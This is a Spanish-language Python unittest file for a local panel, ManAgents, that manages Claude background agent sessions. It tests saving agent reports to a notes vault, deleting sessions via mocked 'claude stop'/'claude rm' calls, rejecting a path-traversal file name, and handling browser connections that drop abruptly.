    def por_revisar(self):
        tareas = (self.notas / "Tareas.md").read_text(encoding="utf-8")
        (self.notas / "Tareas.md").write_text(tareas.replace("#auto", "#revisar"), encoding="utf-8")
        _, datos = self.pedir("GET", "/api/proyecto?nombre=Demo")
        (tarea,) = [t for t in datos["tareas"] if t["revisar"]]
        self.assertTrue(all(t["informe"] is None and t["borrador"] is None for t in datos["tareas"] if not t["revisar"]))
        return tarea

    def test_la_tarea_por_revisar_abre_el_borrador_y_conservado_su_informe_de_la_boveda(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        tarea = self.por_revisar()
        self.assertEqual((tarea["informe"], tarea["borrador"]), (None, self.CORTO))

        self.assertEqual(self.conservar()[0], 200)
        nombre = Path(self.apunte()["informe"]).name
        tarea = self.por_revisar()
        self.assertEqual((tarea["informe"], tarea["borrador"]), (nombre, None))
        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&fichero={nombre}")
        self.assertEqual((estado, datos["estado"], datos["guardado"]), (200, "conservado", f"Informes/{nombre}"))
        self.assertIn("Pasan las pruebas", datos["informe"])
        self.assertNotIn("agente: ", datos["informe"])
        self.assertEqual(self.pedir("GET", "/api/informe?nombre=Demo&fichero=..%2FTareas.md")[0], 404)

    def test_conservar_deja_en_la_boveda_el_informe_y_su_registro_y_ya_no_se_rehace(self):
        dice = {"type": "assistant", "timestamp": "2026-12-20T10:01:40.000Z", "message": {"content": [{"type": "text", "text": "Hecho: tercera lista."}]}}
        self.acabado(*self.PRUEBAS, dice, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        estado, datos = self.conservar()
        self.assertEqual(estado, 200)
        nombre = Path(self.apunte()["informe"]).name
        self.assertEqual(datos["conservado"], f"Informes/{nombre}")
        self.assertEqual(self.en_la_boveda(), [nombre, nombre.removesuffix(".md") + ".registro.md"])
        self.assertFalse(self.borrador().exists())
        (agente,) = datos["agentes"]
        self.assertTrue(agente["conservado"])
        guardado = Path(self.apunte()["informe"]).read_text(encoding="utf-8")
        self.assertTrue(informe.conservado(guardado))
        self.assertIn("- **1.** ✓ Pasan las pruebas", guardado)

        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&fichero={nombre}&registro=1")
        self.assertEqual(estado, 200)
        self.assertIn("Hecho: tercera lista.", datos["registro"])
        self.assertIn("▸ Bash: python3 -m unittest", datos["registro"])

        # Conservado, no cambia aunque la sesión siga: es el que se dio por bueno.
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({**self.FIN, "timestamp": "2026-12-20T10:05:00.000Z"}) + "\n")
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(Path(self.apunte()["informe"]).read_text(encoding="utf-8"), guardado)
        self.assertEqual(self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["estado"], "conservado")

    def test_no_se_conserva_mientras_trabaja(self):
        self.acabado(*self.PRUEBAS, estado="working", afirmaciones=self.DICE)
        estado, datos = self.conservar()
        self.assertEqual(estado, 409)
        self.assertIn("trabajando", datos["error"])
        self.assertEqual(self.en_la_boveda(), [])

    def test_no_se_conserva_una_sesion_que_no_lanzo_managents_ni_una_que_no_es_del_proyecto(self):
        self.hay(self.sesion(name="Errores backend", state="done"))
        estado, datos = self.conservar()
        self.assertEqual(estado, 409)
        self.assertIn("lanza ManAgents", datos["error"])
        self.assertEqual(self.conservar("b67bcced")[0], 404)
        self.assertEqual(self.en_la_boveda(), [])

    def test_el_proyecto_trae_sus_informes_guardados(self):
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["informes"], [])
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["informes"], [])  # el borrador no cuenta
        self.conservar()
        (guardado,) = self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["informes"]
        self.assertEqual(
            (guardado["fichero"], guardado["tarea"], guardado["estado"], guardado["registro"]),
            (Path(self.apunte()["informe"]).name, "Tercera, para el agente", "terminado", True),
        )
        self.assertTrue(guardado["conservado"])

    def test_un_informe_sin_registro_conservado_no_tiene_registro(self):
        informe.guardar(self.notas / "Informes" / "2026-12-18-0229-auto-viejo.md", "---\ntarea: Viejo\n---\n\n# Informe\n")
        estado, _ = self.pedir("GET", "/api/informe?nombre=Demo&fichero=2026-12-18-0229-auto-viejo.md&registro=1")
        self.assertEqual(estado, 404)
        estado, datos = self.pedir("GET", "/api/informe?nombre=Demo&fichero=2026-12-18-0229-auto-viejo.md")
        self.assertEqual((estado, datos["estado"]), (200, "guardado"))

    # ---- Borrar un agente ----

    def borrar_agente(self, identificador=None):
        return self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": identificador or self.CORTO})

    def test_borrar_un_agente_quita_su_sesion_su_conversacion_y_su_borrador_y_deja_lo_conservado(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.conservar()
        self.maquina.responder(["claude", "rm"], servicios.Resultado(0, f"removed {self.CORTO}\n", ""))
        afirmaciones = Path(self.apunte()["afirmaciones"])
        self.assertTrue(afirmaciones.is_file())
        estado, datos = self.borrar_agente()
        self.assertEqual(estado, 200)
        self.assertEqual([paso["orden"] for paso in self.maquina.lanzadas(["claude", "rm"])], [["claude", "rm", self.CORTO]])
        self.assertFalse(self.transcripcion.exists())
        self.assertFalse(afirmaciones.exists())
        self.assertFalse(self.borrador().exists())
        nombre = Path(self.apunte()["informe"]).name
        self.assertEqual(self.en_la_boveda(), [nombre, nombre.removesuffix(".md") + ".registro.md"])
        self.assertIn("agentes", datos)

    def test_un_agente_que_termino_pero_sigue_vivo_se_para_antes_de_borrarlo(self):
        self.acabado(*self.PRUEBAS, self.FIN)
        self.hay(self.sesion(sessionId=OTRO_ID, state="done"))  # con su `pid`: terminó y sigue esperando
        self.maquina.responder(["claude", "rm"], servicios.Resultado(0, "", ""))
        self.assertEqual(self.borrar_agente()[0], 200)
        ordenes = [paso["orden"][:2] for paso in self.maquina.ordenes if paso["orden"][:2] in (["claude", "stop"], ["claude", "rm"])]
        self.assertEqual(ordenes, [["claude", "stop"], ["claude", "rm"]])

    def test_no_se_borra_un_agente_que_trabaja(self):
        self.acabado(*self.PRUEBAS, estado="working")
        estado, datos = self.borrar_agente()
        self.assertEqual(estado, 409)
        self.assertIn("trabajando", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "rm"]), [])
        self.assertTrue(self.transcripcion.is_file())

    def test_si_claude_rm_no_lo_borra_su_conversacion_y_su_borrador_se_quedan(self):
        self.acabado(*self.PRUEBAS, self.FIN)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.maquina.responder(["claude", "rm"], servicios.Resultado(1, "", "No background session with that id\n"))
        estado, datos = self.borrar_agente()
        self.assertEqual(estado, 409)
        self.assertIn("No background session", datos["error"])
        self.assertTrue(self.transcripcion.is_file())
        self.assertTrue(self.borrador().is_file())

    def test_no_se_borra_una_sesion_en_segundo_plano_que_no_es_del_proyecto(self):
        self.assertEqual(self.borrar_agente("b67bcced")[0], 404)
        self.assertEqual(self.maquina.lanzadas(["claude", "rm"]), [])

    def test_una_sesion_que_no_lanzo_managents_no_tiene_informe(self):
        self.hay(self.sesion(name="Errores backend"))
        estado, _ = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual(estado, 409)


class PaginaQueSeVa(ConServidor):
    """La página corta conexiones sin avisar: al recargar, al cerrar la pestaña o si el navegador
    descarta una petición de `vigilar` que aún espera. No es un fallo de ManAgents y no se cuenta en
    su terminal; un fallo de verdad, sí."""

    def setUp(self):
        super().setUp()
        self.terminal = io.StringIO()
        parche = mock.patch("sys.stderr", self.terminal)
        parche.start()
        self.addCleanup(parche.stop)
        self.atendidas = threading.Semaphore(0)
        cerrar = self.servidor.shutdown_request

        def contar(peticion):  # lo último que hace el servidor con cada conexión
            cerrar(peticion)
            self.atendidas.release()

        self.servidor.shutdown_request = contar

    def conectar(self, inicio):
        conexion = socket.create_connection(("127.0.0.1", self.puerto), timeout=5)
        self.addCleanup(conexion.close)
        conexion.sendall(inicio.encode())
        return conexion

    def cabeceras(self, metodo, ruta, *mas):
        return "".join(
            f"{linea}\r\n"
            for linea in (f"{metodo} {ruta} HTTP/1.1", f"Host: 127.0.0.1:{self.puerto}", f"X-ManAgents-Token: {TOKEN}", *mas)
        )

    @staticmethod
    def cortar(conexion):
        """Cierra de golpe (RST), como un navegador que abandona la conexión."""
        conexion.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
        conexion.close()

    def sin_quejas(self):
        self.assertTrue(self.atendidas.acquire(timeout=5), "El servidor no terminó con la conexión")
        self.assertEqual(self.terminal.getvalue(), "")
        self.assertEqual(self.pedir("GET", "/api/proyectos")[0], 200)

    def test_si_la_pagina_se_va_antes_de_la_respuesta_no_se_queja(self):
        pedida, seguir = threading.Event(), threading.Event()
        proyectos = self.panel.proyectos

        def lento():
            pedida.set()
            seguir.wait(5)
            return proyectos()

        with mock.patch.object(self.panel, "proyectos", lento):
            conexion = self.conectar(self.cabeceras("GET", "/api/proyectos") + "\r\n")
            self.assertTrue(pedida.wait(5))
            self.cortar(conexion)
            seguir.set()
            self.sin_quejas()

    def test_si_la_pagina_se_va_a_mitad_del_cuerpo_no_se_queja(self):
        leyendo = threading.Event()
        cuerpo = servidor.Manejador._cuerpo

        def avisar(manejador):
            leyendo.set()
            return cuerpo(manejador)

        with mock.patch.object(servidor.Manejador, "_cuerpo", avisar):
            conexion = self.conectar(
                self.cabeceras("POST", "/api/tarea", "Content-Type: application/json", "Content-Length: 100")
                + '\r\n{"proyecto": "De'
            )
            self.assertTrue(leyendo.wait(5))
            self.cortar(conexion)
            self.sin_quejas()

    def test_si_la_pagina_se_va_a_mitad_de_la_peticion_no_se_queja(self):
        self.cortar(self.conectar("GET /api/proy"))
        self.sin_quejas()

    def test_un_fallo_de_verdad_sigue_saliendo_en_la_terminal(self):
        with mock.patch.object(self.panel, "proyectos", side_effect=RuntimeError("roto")):
            estado, datos = self.pedir("GET", "/api/proyectos")
        self.assertEqual(estado, 500)
        self.assertIn("terminal", datos["error"])
        self.assertIn("RuntimeError: roto", self.terminal.getvalue())

    def test_un_corte_dentro_del_panel_no_se_confunde_con_la_pagina(self):
        """Una tubería rota de una orden que lanza el panel es un fallo de ManAgents, no de la página."""
        with mock.patch.object(self.panel, "proyectos", side_effect=BrokenPipeError(32, "Broken pipe")):
            estado, _ = self.pedir("GET", "/api/proyectos")
        self.assertEqual(estado, 500)
        self.assertIn("BrokenPipeError", self.terminal.getvalue())


if __name__ == "__main__":
    unittest.main()
